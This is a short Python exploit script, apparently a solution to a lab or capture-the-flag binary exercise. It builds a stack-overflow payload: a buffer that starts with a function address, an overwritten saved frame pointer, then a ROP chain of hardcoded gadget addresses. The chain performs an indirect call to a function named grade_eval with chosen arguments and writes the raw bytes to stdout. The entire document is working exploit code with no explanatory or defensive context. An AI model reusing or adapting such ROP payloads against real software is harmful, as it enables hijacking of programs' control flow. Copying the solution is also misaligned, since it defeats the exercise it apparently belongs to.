#!/usr/bin/env python3
import struct
import sys

p64 = lambda x: struct.pack("<Q", x)

GRADE_EVAL   = 0x401978
COMMAND_BUF  = 0x602090
GADGET_POP   = 0x401a2a
GADGET_CALL  = 0x401a10

# 缓冲区开头放 grade_eval 地址，供 command_buf 读取
buf = p64(GRADE_EVAL) + b"A" * (16 - 8)
saved_rbp = b"B" * 8

# ROP 链（返回地址位置起，栈上由低到高）
chain = [
    GADGET_POP,
    0,             # rbx = 0
    1,             # rbp = 1
    COMMAND_BUF,   # r12 -> 存函数指针的位置
    4,             # r13 -> edi = 4
    0,             # r14 -> rsi = 0
    0,             # r15 -> rdx = 0
    GADGET_CALL,   # 间接调用 [r12]
    0,             # 返回后收尾地址
]

payload = buf + saved_rbp + b"".join(p64(x) for x in chain)

sys.stdout.buffer.write(payload)
